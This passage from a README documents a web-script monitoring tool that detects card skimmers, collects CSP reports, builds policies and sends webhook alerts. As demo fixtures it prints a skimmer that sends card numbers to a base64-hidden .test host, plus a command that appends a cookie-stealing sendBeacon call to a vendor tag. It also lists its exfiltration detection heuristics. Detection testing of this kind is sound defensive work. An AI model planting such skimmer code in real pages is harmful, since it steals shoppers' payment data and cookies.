another host is `high`), and one level up on a payment page. `--fail-on high` exits 5 when
the scan raised anything that severe; it wins over `--fail-on-unauthorized` (4) and an
incomplete scan (3). Resolving a finding needs a note, and every step lands in the audit
trail next to the authorization events.

Inline scripts have no URL, so they are identified by page and position. To keep that
stable, a scan first matches each inline block with the page's known blocks by exact body,
then by normalized body, then by token similarity, and only then by position. Adding an
A/B-test snippet in front of the checkout's config makes one new script, not three changed
ones:

```console
$ # an A/B-test snippet is added in front of the checkout's inline config
$ uv run sentinel scan run demo
scan d22b1a0e-dfdb-44a2-ac96-1d44dee70cdb of demo: completed in 0.07s (2 pages: 2 ok)
  ok       http://127.0.0.1:8000/checkout.html [payment]  200  7 scripts (1 new)
      headers: CSP report-only, nosniff, Referrer-Policy
      + http://127.0.0.1:8000/checkout.html#inline-3  (classic, pending)  sha384-FX8LLUZipr6QjrK…
        http://127.0.0.1:8000/checkout.html#inline-1  (classic, approved, nonce)  sha384-lXDOInm1aF5PqqU…
        http://127.0.0.1:8000/checkout.html#inline-2  (importmap, approved)  sha384-RK3hVJoVsFjKTgJ…
…
findings: 1 (review with: sentinel findings show ID)
  MEDIUM   4edbb921-7db9-4ccb-9dbe-727e59676e2a  New inline script on a payment page: http://127.0.0.1:8000/checkout.html#inline-3
           a new inline script; runs on a payment page
$ git checkout -- examples    # put the fixtures back
```

A script that appears on a page an earlier scan already inventoried is a finding (`low`
inline, `medium` external, `high` from a host no other script of the site uses, one level
up on a payment page). A page's first successful scan is its baseline, so registering a
new page doesn't flood the findings.

### Skimmer heuristics

Change review says *that* a script changed; the heuristics say what the code *does*. They
look for exfiltration sinks (`navigator.sendBeacon`, `fetch`, `XMLHttpRequest`, image
pixels, WebSockets, jQuery's `$.ajax`) and where each one sends, payment card fields and
listeners on form input, cookies and web storage, hard-coded wallet addresses, patterns
that match them and clipboard access, `eval` and `new Function` (worst on decoded text),
packers, obfuscator-style `_0x` names, and scripts injected with `createElement`,
`document.write` or `import()`. Before the rules run, `atob("…")`,
`String.fromCharCode(…)`, reversed strings and `"a" + "b"` on literals are evaluated, so a
host hidden that way is still a host. Signals are combined into verdicts, which is where
the weight is: card fields plus a send to a host that is neither the script's own nor the
site's is `high`, a wallet address together with the clipboard is `high`, a lone `fetch`
is nothing.

A page's first scan is normally its baseline. A script that already looks like a skimmer
then is reported as `script.suspicious` instead of quietly becoming part of it. Here a
promo page that is already compromised is added to monitoring:

```html
<script>
document.addEventListener("submit", function () {
  var v = document.querySelector("#cc-number").value;
  new Image().src = atob("aHR0cHM6Ly9weC5za2ltLnRlc3QvZw==") + "?v=" + v;
});
</script>
```

```console
$ uv run sentinel pages add demo http://127.0.0.1:8000/promo.html --payment
added page http://127.0.0.1:8000/promo.html (payment page)
$ uv run sentinel scan run demo --fail-on high
…
warning: payment pages run 2 scripts that are not approved (PCI DSS 6.4.3); review them with: sentinel scripts list demo
findings: 1 (review with: sentinel findings show ID)
  CRITICAL e109ba49-777e-4d1a-8e89-bf3fc9f67d4b  Suspicious script on a payment page: http://127.0.0.1:8000/promo.html#inline-1
           found on the page's first scan; sends data to a host it hides: px.skim.test; reads payment card fields (cc-number) and sends data to px.skim.test; watches form input (submit) and sends data to px.skim.test; is obfuscated: sensitive text hidden by encoding; runs on a payment page
$ echo $?
5
$ uv run sentinel findings show e109ba49-777e-4d1a-8e89-bf3fc9f67d4b
finding e109ba49-777e-4d1a-8e89-bf3fc9f67d4b (demo): script.suspicious, open
  CRITICAL Suspicious script on a payment page: http://127.0.0.1:8000/promo.html#inline-1
           found on the page's first scan; sends data to a host it hides: px.skim.test; reads payment card fields (cc-number) and sends data to px.skim.test; watches form input (submit) and sends data to px.skim.test; is obfuscated: sensitive text hidden by encoding; runs on a payment page
  pages [payment]: http://127.0.0.1:8000/promo.html
  verdicts:
    HIGH     exfil.hidden_destination: sends data to a host it hides: px.skim.test
    HIGH     skimmer.card_data: reads payment card fields (cc-number) and sends data to px.skim.test
    HIGH     skimmer.form_data: watches form input (submit) and sends data to px.skim.test
    MEDIUM   obfuscation.packed: is obfuscated: sensitive text hidden by encoding
  signals (5):
    collect.form_listener  submit
      addEventListener("submit", function () { var v = document.querySelector("#cc-number").value; new Image().src = atob( …
    collect.card_field  cc-number
      "#cc-number").value; new Image().src = atob("aHR0cHM6Ly9weC5za2ltLnRlc3QvZw==") + "?v=" + v; });
    exfil.image  px.skim.test  [hidden]
      Image().src = atob("aHR0cHM6Ly9weC5za2ltLnRlc3QvZw==") + "?v=" + v; });
    obfuscation.encoded  base64
      atob("aHR0cHM6Ly9weC5za2ltLnRlc3QvZw==") + "?v="
    url.hidden  px.skim.test  [hidden]
      atob("aHR0cHM6Ly9weC5za2ltLnRlc3QvZw==") + "?v="
$ uv run sentinel scripts inspect demo 'http://127.0.0.1:8000/promo.html#inline-1'
http://127.0.0.1:8000/promo.html#inline-1
  version sha384-9DPh2U7gpZsOCDmO1/xj8Zj/tytZhK5OC5nAWgLUGts2wIsS60geQRQrIuZA98J3  (first seen 2026-11-26 10:19Z)
  its own hosts: 127.0.0.1
  verdicts:
  …  (the same verdicts and signals as above)
  hidden hosts: px.skim.test
```

`sentinel scripts inspect` runs the heuristics on any stored version (`--version` takes an
id, SHA-384 or SRI prefix) without recording anything. `sentinel inspect FILE` needs no
database at all: use it on a vendor script before approving it, or on your own bundles in
CI. "Its own" hosts matter, so pass them: the same payment library is a skimmer when it
posts card fields to a host nobody vouched for, and fine when that host is the one it's
served from:

```console
$ uv run sentinel inspect tests/fixtures/heuristics/benign/psp_elements.js --fail-on high
tests/fixtures/heuristics/benign/psp_elements.js
  verdicts:
    HIGH     skimmer.card_data: reads payment card fields (cc-csc, cc-number) and sends data to pay.vendor.test
  signals (3):
    collect.card_field  cc-number
      "[autocomplete=cc-number]").value; var cvc = form.querySelector("[autocomplete=cc-csc]").value; return fetch("ht …
    collect.card_field  cc-csc
      "[autocomplete=cc-csc]").value; return fetch("https://pay.vendor.test/v1/tokens", { method: "POST", body …
    exfil.fetch  pay.vendor.test  [literal]
      fetch("https://pay.vendor.test/v1/tokens", { method: "POST", body: JSON.stringify({ number: pan, cvc: cvc }) …
$ echo $?
5
$ uv run sentinel inspect tests/fixtures/heuristics/benign/psp_elements.js \
    --script-host pay.vendor.test --fail-on high
tests/fixtures/heuristics/benign/psp_elements.js
  verdicts: none
  …
$ echo $?
0
```

[`tests/fixtures/heuristics/`](tests/fixtures/heuristics) holds the synthetic corpus the
rules are tested against: 13 skimmer-shaped samples (card and form exfiltration over
beacons, pixels, XHR, WebSockets and jQuery, hosts hidden with base64, char codes and
string joining, wallet swaps, `eval(atob(…))`, a packer, a hidden loader) and 7 benign
look-alikes (an analytics tag, a PSP library, a tag manager, first-party checkout code,
client-side card validation, a bundle, a separate collection host). Each declares the
exact verdicts it must get. All of them are inert, and every host is on the reserved
`.test` TLD.

(Output from a real run against PostgreSQL 16.)

### Collect CSP reports

Point a policy's reporting at the collector. With the Reporting API (`report-to`):

```http
Reporting-Endpoints: csp="https://sentinel.example.com/v1/reports/csp/shop"
Content-Security-Policy-Report-Only: script-src 'self' https://pay.vendor.test; report-to csp; report-uri https://sentinel.example.com/v1/reports/csp/shop
```

`report-uri` is kept next to `report-to` for browsers that only support the older format.
Both formats go to the same URL. Sending the two synthetic payloads in
[`examples/csp-reports/`](examples/csp-reports) to a site registered with
`https://shop.example.com`:

```console
$ curl -s -X POST localhost:8080/v1/reports/csp/shop -H 'content-type: application/csp-report' \
    --data-binary @examples/csp-reports/report-uri.json
{
  "site": "shop",
  "format": "csp-report",
  "mode": "direct",
  "received": 1,
  "accepted": 1,
  "groups_new": 1,
  "groups_updated": 0,
  "dropped": {}
}
$ curl -s -X POST localhost:8080/v1/reports/csp/shop -H 'content-type: application/reports+json' \
    --data-binary @examples/csp-reports/reporting-api.json
{
  "site": "shop",
  "format": "reporting-api",
  "mode": "direct",
  "received": 6,
  "accepted": 3,
  "groups_new": 2,
  "groups_updated": 0,
  "dropped": {
    "not_csp": 1,
    "foreign_document": 1,
    "extension": 1
  }
}
```

The batch had a deprecation report sharing the endpoint, a report about another site's
page and one caused by a browser extension; those were counted and dropped. Two reports of
the same blocked beacon, differing only in their query strings, became one group:

```console
$ sentinel csp violations shop --order count
3 groups, 4 reports
     2x  enforce  connect-src      https://collect.skim.test/beacon
         on https://shop.example.com/checkout from https://cdn.vendor.test/analytics/v2/tag.js:1  (last 2026-11-27 10:09:54Z)
     1x  enforce  script-src-elem  inline
         on https://shop.example.com/ from https://shop.example.com/:14  (last 2026-11-27 10:09:54Z)
         sample: window.dataLayer=window.dataLayer||[];fu
     1x  report   script-src-elem  https://collect.skim.test/c.js
         on https://shop.example.com/checkout from https://shop.example.com/checkout:1  (last 2026-11-27 10:09:54Z)
$ sentinel csp show shop a01153ca-1225-4fee-b19e-49011fba283a
CSP violation a01153ca-1225-4fee-b19e-49011fba283a (shop): reported 2 times
  directive:   connect-src (enforce)
  blocked:     https://collect.skim.test/beacon [url] (host collect.skim.test)
  page:        https://shop.example.com/checkout
  source:      https://cdn.vendor.test/analytics/v2/tag.js:1:4120
  seen:        2026-11-27 10:09:54Z to 2026-11-27 10:09:54Z (last via reporting-api)
  policy:      default-src 'self'; connect-src 'self' https://pay.vendor.test; report-to csp
```

The card number and e-mail address in the payloads' query strings were never stored.
Preflights are answered for the site's own origins only:

```console
$ curl -s -o /dev/null -D - -X OPTIONS localhost:8080/v1/reports/csp/shop \
    -H 'origin: https://shop.example.com' -H 'access-control-request-method: POST'
HTTP/1.1 204 No Content
vary: Origin
access-control-allow-origin: https://shop.example.com
access-control-allow-methods: POST
access-control-allow-headers: content-type
access-control-max-age: 86400
```

Over the rate limit the collector answers `429` with `Retry-After` and records nothing;
a body over `SENTINEL_CSP_MAX_BODY_BYTES` gets `413`, another content type `415`.
`sentinel csp ingest SITE FILE` replays a saved payload through the same validation and
grouping (without the rate limit).

(Output from a real run against PostgreSQL 16; the date and server headers are omitted.)

### High-volume ingest and rolling aggregates

By default the collector writes each request's reports before answering (`direct`), which
is why the responses above can say how many groups were new. For more traffic, pick a mode
with `SENTINEL_CSP_INGEST_MODE`:

- `buffered`: reports go into an in-process buffer and the request is answered at once. A
  background flusher writes everything waiting every `SENTINEL_CSP_FLUSH_INTERVAL_SECONDS`,
  or as soon as `SENTINEL_CSP_FLUSH_REPORTS` are waiting. A full buffer (or a database
  outage that keeps it full) gets `503` with `Retry-After`.
- `kafka`: reports are published to `SENTINEL_KAFKA_TOPIC`, keyed by site, and the request
  is answered once the broker has them. `sentinel csp consume` writes them, storing how
  far it got in the same transaction, so a restart or a redelivered message never counts a
  report twice. Install the extra first: `pip install 'script-sentinel[kafka]'` (or
  `uv sync --extra kafka`).

```console
$ SENTINEL_CSP_INGEST_MODE=buffered SENTINEL_CSP_FLUSH_INTERVAL_SECONDS=5 sentinel serve --port 8080
$ curl -s -X POST localhost:8080/v1/reports/csp/shop -H 'content-type: application/csp-report' \
    --data-binary @examples/csp-reports/report-uri.json
{
  "site": "shop",
  "format": "csp-report",
  "mode": "buffered",
  "received": 1,
  "accepted": 1,
  "groups_new": null,
  "groups_updated": null,
  "dropped": {}
}
$ curl -s -H "authorization: Bearer $KEY" localhost:8080/v1/csp/ingest
{
  "mode": "buffered",
  "pending": 1,
  "max_pending": 50000,
  "flush_at": 1000,
  "flush_interval_seconds": 5.0,
  "flushes": 0,
  "failed_flushes": 0,
  "written": 0,
  "dropped": {},
  "refused": 0,
  "last_flush_at": null,
  "last_error": null
}
$ sleep 6; curl -s -H "authorization: Bearer $KEY" localhost:8080/v1/csp/ingest | jq -c '{pending, flushes, written}'
{"pending":0,"flushes":1,"written":1}
```

Kafka mode runs the API and the consumer as separate processes:

```console
$ export SENTINEL_KAFKA_BOOTSTRAP_SERVERS=localhost:9092 SENTINEL_KAFKA_TOPIC=sentinel.csp-reports
$ SENTINEL_CSP_INGEST_MODE=kafka sentinel serve --port 8080
$ sentinel csp consume        # runs until SIGINT/SIGTERM; --idle-exit N for batch jobs
```

CI runs this against a real broker: it posts a payload in kafka mode, checks that
`consume` writes it, and that a second `consume` reads nothing new.

Whatever the mode, accepted reports are also counted per hour, directive and blocked host
(or keyword), so "what is being blocked, and is it new?" is a window query. After the two
example payloads:

```console
$ sentinel csp rollups shop
shop: 4 reports in the last 24h (the 24h before: 0)
  ·······················█  2026-11-27 11:00Z to 2026-11-28 11:00Z
    count  before  directive         blocked
        2       0  connect-src       collect.skim.test  NEW
        1       0  script-src-elem   collect.skim.test  NEW
        1       0  script-src-elem   inline  NEW
$ sentinel csp rollups shop --by blocked --hours 6
shop: 4 reports in the last 6h (the 6h before: 0)
  ·····█  2026-11-28 05:00Z to 2026-11-28 11:00Z
    count  before  blocked
        3       0  collect.skim.test  NEW
        1       0  inline  NEW
```

`NEW` means nothing like it in the window before. `GET /v1/sites/{name}/csp/rollups`
returns the same as JSON with an hourly series, and `sentinel csp prune` deletes buckets
past the retention.

[`examples/csp_load.py`](examples/csp_load.py) sends synthetic Reporting API batches (all
hosts on `.test`) to a running collector. One local run per mode: 2,000 requests of 20
reports each (40,000 reports in about 6,000 groups), 32 concurrent connections, one
uvicorn process and PostgreSQL 16 on the same 2-vCPU machine as the load generator, rate
limit raised out of the way:

| Mode | Wall time | Reports/s | Responses | Written |
| --- | --- | --- | --- | --- |
| `direct` | 27.0 s | 1,482 | 2,000 × `202` | 40,000 |
| `buffered` | 12.8 s | 3,132 | 2,000 × `202` | 40,000 (23 flushes) |

These are single runs on a small shared machine, so read them as the relative effect of
batching, not as capacity numbers. The first version of this test found direct mode
deadlocking on PostgreSQL under concurrent writes (684 of 2,000 requests failed with
`500`); writing rows in key order fixed it.

### Build a policy

Once the inventory is approved, `sentinel csp suggest` writes a policy from it. Script
sources come only from approved scripts, as each page's latest scan saw them: same-origin
code is `'self'`, third-party code a host source, and each inline block (import maps
included) its SHA-384. The fixed parts (`object-src 'none'`, `base-uri`, `form-action`,
`frame-ancestors`) and the reporting endpoint are added around it. On the fixture shop,
after the authorization steps above:

```console
$ export SENTINEL_PUBLIC_URL=https://sentinel.example.test
$ sentinel csp suggest demo --header
default-src 'self'; script-src 'self' http://127.0.0.1:8001 'sha384-lXDOInm1aF5PqqUrDg5CaId7/zhFcRp49CafOH2uDqHBYq9Cjkh80E/lvWCymFNd' 'sha384-RK3hVJoVsFjKTgJPhBxSJlDBHPPgz5SE/MNDyp0+mICpi5jntkCJ4NKrlLRr2Zge' 'sha384-uSDeh2gpqss7OOrawb/JIij+WBkYw1iTiTHTRtATI9YGIJbSgONtpw8oncp5XGKD'; object-src 'none'; base-uri 'self'; form-action 'self'; frame-ancestors 'self'; report-uri https://sentinel.example.test/v1/reports/csp/demo; report-to csp
$ sentinel csp suggest demo
...
  script-src
    'self'                                                      inventory  approved: http://127.0.0.1:8000/js/app.js (+1 more)
    http://127.0.0.1:8001                                       inventory  approved: http://127.0.0.1:8001/analytics/v2/tag.js (+1 more)
    'sha384-lXDOInm1aF5PqqUrDg5CaId7/zhFcRp49CafOH2uDqHBYq9Cj…  inventory  approved inline script: http://127.0.0.1:8000/checkout.html#inline-1
    'sha384-RK3hVJoVsFjKTgJPhBxSJlDBHPPgz5SE/MNDyp0+mICpi5jnt…  inventory  approved import map: http://127.0.0.1:8000/checkout.html#inline-2
    'sha384-uSDeh2gpqss7OOrawb/JIij+WBkYw1iTiTHTRtATI9YGIJbSg…  inventory  approved inline script: http://127.0.0.1:8000/index.html#inline-1
...
Pinned but not integrity-checked by the browser; add:
  http://127.0.0.1:8001/analytics/v2/tag.js
    integrity="sha384-raygKpbLnYdKgM3/yZTB+rNJEmEUx75tgDCpLy3OMpv6OlnikQK3g4yXoPd2vFCD" crossorigin
```

Pending and rejected scripts are left out and listed (enforcing the policy blocks them),
and when a host source that an approved script needs also lets an unapproved one in (a
pending tag on the same CDN origin as an approved library), a warning says so and
`--granularity directory` or `url` narrows it. `--page URL` builds a policy for one page,
such as the checkout, and `--nonce` covers nonce-carrying scripts with `'nonce-{nonce}'`
for the server to fill in per response.

Reports fill in the directives the inventory knows nothing about. After a few synthetic
report-only reports about the checkout (six of each):

```console
$ sentinel csp suggest demo
...
  style-src
    'self'                                                      baseline   copied from default-src
    'unsafe-inline'                                             reports    6 reports
  img-src
    'self'                                                      baseline   copied from default-src
    https://img.cdn.test                                        reports    6 reports
...
Asked for by reports, not included:
  connect-src  https://api.vendor.test                       6 reports  connect-src can carry data out; include it with from_reports=all
  script-src   https://cdn.unknown.test                      6 reports  script sources come from the approved inventory only; scan and approve it
```

Two rules keep the builder from undoing the monitoring: a script host that browsers were
asked to load but that isn't in the approved inventory is never added (that is exactly
what a skimmer looks like from the reports), and `connect-src`, `form-action` and
`worker-src`, which can carry data out, take report-derived sources only with
`--from-reports all`. A host that a high or critical finding mentions is never added, and
a source needs `--min-reports` (5) reports in the `--hours` window (168).

`sentinel csp compare` decides every script on every page, as the latest scan saw it,
against each policy the page serves (its CSP headers and `<meta>` policies, and its
report-only policy) and against the suggestion. The fixture checkout serves
`script-src 'self' http://127.0.0.1:8001 'nonce-demo-nonce'` as report-only, and the
import map carries no nonce:

```console
$ sentinel csp compare demo
http://127.0.0.1:8000/checkout.html (scanned 2026-11-29 10:14Z, payment page)
  enforced:    (none)
  report-only: script-src 'self' http://127.0.0.1:8001 'nonce-demo-nonce'; report-uri /csp-reports
  ! report-only: object-src is not 'none': plugins can load script-capable content
  ! report-only: no base-uri: an injected <base> can redirect relative script URLs
  status   script                                                   enforced  report-only    suggested
  approved http://127.0.0.1:8000/checkout.html#inline-1                    -      allowed      allowed
  approved http://127.0.0.1:8000/checkout.html#inline-2                    -      BLOCKED      allowed
  approved http://127.0.0.1:8000/js/app.js                                 -      allowed      allowed
  approved http://127.0.0.1:8001/analytics/v2/tag.js                       -      allowed      allowed
  approved http://127.0.0.1:8001/payments/v3/elements.js                   -      allowed      allowed
  approved http://127.0.0.1:8000/js/checkout.mjs                           -      allowed      allowed
...
Summary:
  enforced     0 approved blocked, 0 unapproved allowed, 0 unknown
  report-only  1 approved blocked, 0 unapproved allowed, 0 unknown
  suggested    0 approved blocked, 0 unapproved allowed, 0 unknown
```

Switching that report-only policy to enforcement would have broken the checkout's import
map. `--candidate "…"` adds any policy as another column, and recent reports are
evaluated against the suggestion and the candidate too. The evaluator follows CSP Level 3:
directive fallback (`script-src-elem` → `script-src` → `default-src`), host, scheme,
port and path matching with the `http:` → `https:` upgrade, `'unsafe-inline'` ignored
next to a nonce or hash, `'strict-dynamic'` ignoring host sources, integrity metadata
matched against hash sources, and every policy in a header enforced. Nonces are compared
through the short digest the scanner keeps, never stored themselves. What stored data
can't decide (an inline block reported by a browser, a SHA-256 source for a body that
wasn't kept) is `unknown`, not a guess.

`sentinel csp checklist` turns it into the rollout steps:

```console
$ sentinel csp checklist demo
demo: not ready to enforce (6 pass, 3 warn, 2 fail, 1 todo)
  [PASS] Every page has a successful scan  (inventory.scanned)
  [PASS] Every script is approved or rejected (PCI DSS 6.4.3)  (inventory.authorized)
  [PASS] Payment pages serve a report-only (or enforced) policy  (report_only.deployed)
  [PASS] Deployed policies report violations  (reporting.configured)
  [WARN] The collector is receiving reports  (reporting.receiving)
         No report has ever arrived for this site. A quiet policy and a broken report-uri look the same: trigger a test violation to tell them apart.
  [FAIL] The deployed policies allow every approved script  (policy.covers_inventory)
         Enforcing would block these approved scripts; the suggestion allows them.
         - http://127.0.0.1:8000/checkout.html#inline-2
  [PASS] The deployed policies block scripts nobody approved  (policy.blocks_unapproved)
  [PASS] Script violations in the window are explained by the inventory  (reports.explained)
  [FAIL] Nonces change on every response  (inline.nonces_rotate)
         The same nonce came back in two scans: anyone who reads it once can reuse it, so it protects nothing. Generate a fresh random nonce per response.
         - http://127.0.0.1:8000/checkout.html
  [WARN] The deployed policies have no obvious weaknesses  (policy.strict)
         - http://127.0.0.1:8000/checkout.html: no base-uri: an injected <base> can redirect relative script URLs
         - http://127.0.0.1:8000/checkout.html: object-src is not 'none': plugins can load script-capable content
  [WARN] Pinned third-party scripts carry an integrity attribute  (sri.pinned)
         - http://127.0.0.1:8001/analytics/v2/tag.js integrity=sha384-raygKpbLnYdKgM3/yZTB+rNJEmEUx75tgDCpLy3OMpv6OlnikQK3g4yXoPd2vFCD
  [TODO] Enforce the policy  (enforce)
         Fix first: policy.covers_inventory, inline.nonces_rotate
```

The fixture serves the same nonce on every response, and two scans are enough to see it.
`--fail-if-not-ready` exits 6 when a step fails, for a deploy pipeline. The same three
views are `GET /v1/sites/{name}/csp/suggestion`, `/csp/compare` and `/csp/checklist`.

(Output from real runs against PostgreSQL 16. Lines marked `...` are trimmed, and so are
some of the checklist's detail lines.)

### Run the worker and get alerts

`sentinel worker` scans every site when it is due and posts webhooks. Register a webhook
first; its signing secret is shown once. Here a local receiver
([`examples/webhook_receiver.py`](examples/webhook_receiver.py), which verifies every
signature) answers `503` to its first request:

```console
$ uv run sentinel webhooks add ops http://127.0.0.1:9100/hooks --min-severity low
ops                  enabled  json  >= low      (all sites)  http://127.0.0.1:9100/hooks
    events: findings.raised, scan.failed, scan.recovered  secret: whsec_Ht8+…
secret (store it now; it is not shown again): whsec_…
$ uv run python examples/webhook_receiver.py --port 9100 --secret "$SECRET" --fail-first 1 &
$ uv run sentinel schedule list
demo                     every 168h  due now (never scanned)    last ok never
$ uv run sentinel worker --once
demo: scanned (completed scan 515c1d30-da20-48c2-8760-33903c40b552, 0 findings)
$ uv run sentinel schedule list
demo                     every 168h  next 2026-12-07 10:24Z     last ok 2026-11-30 10:24Z
```

`sentinel worker` without `--once` polls every `SENTINEL_WORKER_POLL_SECONDS` until it gets
SIGINT or SIGTERM. Now the vendor tag is compromised, and the site is made due at once
instead of in seven days:

```console
$ echo 'navigator.sendBeacon("https://collect.skim.test/c", document.cookie);' \
    >> examples/fixture-cdn/analytics/v2/tag.js
$ uv run sentinel schedule run-now demo
demo                     every 168h  next 2026-11-30 10:24Z     last ok 2026-11-30 10:24Z
$ uv run sentinel worker --once
demo: scanned (completed scan 13fcf3a8-b892-4a1c-8d5f-02af8dd89033, 1 finding)
webhooks: 0 delivered, 1 to retry, 0 failed
$ uv run sentinel worker --once          # a second later (SENTINEL_WEBHOOK_RETRY_BASE_SECONDS=1)
webhooks: 1 delivered, 0 to retry, 0 failed
$ uv run sentinel webhooks deliveries ops
2026-11-30 10:24:16Z  delivered ops              findings.raised  attempts 2 HTTP 204  a39a10f7-53b7-4cbc-a43e-c611460db14b
$ uv run sentinel alerts list
2026-11-30 10:24:16Z  high     findings.raised  1 new finding on demo (worst: high)  (to 1 webhook)
```

What the receiver got on the second attempt (trimmed with `jq`; both attempts carried the
same `webhook-id`):

```json
{
  "id": "a39a10f7-53b7-4cbc-a43e-c611460db14b",
  "verified": true,
  "answered": 204,
  "payload": {
    "type": "findings.raised",
    "site": "demo",
    "severity": "high",
    "summary": "1 new finding on demo (worst: high)",
    "text": ":rotating_light: *script-sentinel: 1 new finding on demo (worst: high)*\n• *high* script.changed: Script changed: http://127.0.0.1:8001/analytics/v2/tag.js",
    "data": {
      "scan_id": "13fcf3a8-b892-4a1c-8d5f-02af8dd89033",
      "trigger": "schedule",
      "total": 1,
      "counts": { "high": 1 }
    }
  }
}
```

With `--format slack` the body is just `text` and `blocks`, which a Slack incoming webhook
accepts as is. Every request carries `webhook-id`, `webhook-timestamp` and
`webhook-signature` (`v1,` + base64 HMAC-SHA256 of `id.timestamp.body`, keyed with the
secret's base64 part), the [Standard Webhooks](https://www.standardwebhooks.com/) scheme,
so its libraries can verify them; `script_sentinel.webhooks.verify()` does the same in
Python. A site whose scans keep failing raises `scan.failed` (once per streak; here after
one failure):

```console
$ SENTINEL_SCAN_FAILURE_ALERT_AFTER=1 uv run sentinel worker --once
broken: failed (failed scan 11fc6229-928a-445d-be71-6dbf3d3997da, 0 findings): no page could be inventoried: http://127.0.0.1:8000/gone.html: http_error 404
webhooks: 1 delivered, 0 to retry, 0 failed
$ uv run sentinel schedule list
broken                   every  24h  next 2026-11-30 10:28Z     last ok never  [1 failed in a row]
    last error: no page could be inventoried: http://127.0.0.1:8000/gone.html: http_error 404
demo                     every 168h  next 2026-12-07 10:24Z     last ok 2026-11-30 10:24Z
$ uv run sentinel alerts list --kind scan.failed
2026-11-30 10:24:22Z  high     scan.failed      the scheduled scan of broken failed  (to 1 webhook)
```

The failed scan is kept (it is evidence the check ran), the next attempt backs off
exponentially (5 minutes, doubling, at most 6 hours and never past the interval), and the
scan that ends the streak sends `scan.recovered`. `schedule list` flags a site as
`OVERDUE` when it has had no successful scan for seven days (PCI DSS 11.6.1). Any scan,
including `scan run` and the API, moves the schedule on. Also: `schedule pause|resume`,
`webhooks update --disable` (pending deliveries wait), `webhooks test`, `webhooks
rotate-secret` and `webhooks retry DELIVERY_ID`.

#### Encrypt webhook URLs and secrets at rest

A signing secret is an HMAC key, so unlike an API key it can't be stored as a hash: the
worker needs the key itself. A Slack incoming webhook URL is a credential too. With a
keyring, both are stored encrypted, so a database backup, a replica or read-only database
access no longer gives them away:

```console
$ export SENTINEL_WEBHOOK_KEYS=$(uv run sentinel webhooks keygen --key-id k2026a)
$ uv run sentinel webhooks add ops http://127.0.0.1:9100/hooks --min-severity info
ops                  enabled  json  >= info     (all sites)  http://127.0.0.1:9100/hooks
    events: findings.raised, scan.failed, scan.recovered  secret: whsec_3hIf…  stored: encrypted (k2026a)
secret (store it now; it is not shown again): whsec_…
$ uv run sentinel webhooks list
legacy               enabled  json  >= info     (all sites)  http://127.0.0.1:9100/hooks
    events: findings.raised, scan.failed, scan.recovered  secret: whsec_tqw0…  stored: plaintext
ops                  enabled  json  >= info     (all sites)  http://127.0.0.1:9100/hooks
    events: findings.raised, scan.failed, scan.recovered  secret: whsec_3hIf…  stored: encrypted (k2026a)
$ uv run sentinel webhooks reseal --check; echo "exit $?"
legacy               url    plaintext -> k2026a  sealed
legacy               secret plaintext -> k2026a  sealed
ops                  url    k2026a -> k2026a  current
ops                  secret k2026a -> k2026a  current
2 sealed, 0 rewrapped, 0 decrypted, 2 current, 0 unreadable (nothing written)
exit 8
$ uv run sentinel webhooks reseal
…
2 sealed, 0 rewrapped, 0 decrypted, 2 current, 0 unreadable
$ psql -At -c "SELECT name, left(url, 40) || '…', left(secret, 30) || '…' FROM webhooks ORDER BY name"
legacy|sealed:v1:k2026a:BTw92CV8D-ip2T1hwunx4dK…|sealed:v1:k2026a:CE46ykAL4K8Sf…
ops|sealed:v1:k2026a:U6qdZLIJNoJtBSTYBZ9BZNe…|sealed:v1:k2026a:EgTr19qePvFW9…
```

- **The format** is `sealed:v1:<key id>:<base64url(nonce ‖ ciphertext ‖ tag)>`: AES-256-GCM
  with a random 96-bit nonce per value. The authenticated data names the row and field
  (`webhook/<id>/url`), so someone who can write the database but has no key can't copy
  one webhook's sealed URL into another to redirect its alerts; it just won't open.
- **The keyring** is `ID=BASE64` entries, comma- or newline-separated, in
  `SENTINEL_WEBHOOK_KEYS` or a file named by `SENTINEL_WEBHOOK_KEYS_FILE` (a Docker or
  Kubernetes secret). The first key encrypts; the rest only decrypt. The API, the worker and
  the CLI all need it, and a malformed keyring stops them at startup with a message that
  never echoes key material.
- **Rotating a key:** put a new key first (`SENTINEL_WEBHOOK_KEYS=new=…,old=…`), restart, run
  `webhooks reseal` (it reports `rewrapped`), then drop the old key. `reseal --check` exits
  8 while anything is still plaintext or under an older key, for a CI or compliance check.
- **If a key goes missing,** nothing is sent unsigned or to a guessed URL. The delivery is
  retried with the reason recorded (`cannot open the credentials of webhook ops: sealed
  with key 'k2026a', but no keyring is configured …`), so it goes out once the keyring is
  back, and fails for good after `SENTINEL_WEBHOOK_MAX_ATTEMPTS` like any other failure.
  `webhooks list` and `GET /v1/webhooks` still list the webhook, with `url: null` and the
  reason in `credentials_error`.
- **Without a keyring** values are stored as given, as before; rows written then keep
  working after a keyring is added, and `reseal` encrypts them. `reseal --plaintext`
  decrypts everything, which you need before downgrading below migration 0012.

This protects copies of the database. A process that holds both the database and the
keyring can still read the credentials, so keep the keyring out of database backups and
away from people who only administer the database.

#### Keep the keyring wrapped by Vault Transit

The keyring itself still sits in the environment or a mounted secret, where `docker
inspect`, a copy of the deployment config or a leaked keys file gives it away. With
[Vault](https://developer.hashicorp.com/vault/docs/secrets/transit) or OpenBao's Transit
engine, each entry can hold its key *wrapped* instead (envelope encryption): `ID=vault:v1:…`,
ciphertext that only Vault can open. The API, the worker and the CLI unwrap each entry once
at startup and keep the plain key in memory. Below, the toy engine in
`examples/vault_transit.py` stands in for Vault (`python examples/vault_transit.py`); CI
runs the same steps against a real Vault dev server.

```console
$ export SENTINEL_VAULT_ADDR=http://127.0.0.1:8200 SENTINEL_VAULT_TOKEN=dev-token SENTINEL_VAULT_TRANSIT_KEY=sentinel
$ uv run sentinel webhooks keyring; echo "exit $?"
transit key transit/sentinel at http://127.0.0.1:8200, latest version v1
k2026a               seals  plaintext  (wrap it: sentinel webhooks wrap-keys)
exit 0
$ uv run sentinel webhooks wrap-keys > keys.wrapped
k2026a               plaintext -> vault v1  wrapped
1 of 1 keys changed (transit/sentinel at http://127.0.0.1:8200, v1)
$ cut -c1-40 keys.wrapped
k2026a=vault:v1:YCqptGOC8+4qMsSLRNkmglMf
$ export SENTINEL_WEBHOOK_KEYS="$(cat keys.wrapped)"
$ uv run sentinel webhooks list
ops                  enabled  json  >= info     (all sites)  http://127.0.0.1:9100/hooks
    events: findings.raised, scan.failed, scan.recovered  secret: whsec_qZ1q…  stored: encrypted (k2026a)
$ curl -s -X POST -H "x-vault-token: dev-token" localhost:8200/v1/transit/keys/sentinel/rotate
{"request_id": "53bc2e6ef9ad98db", "data": {"latest_version": 2}}
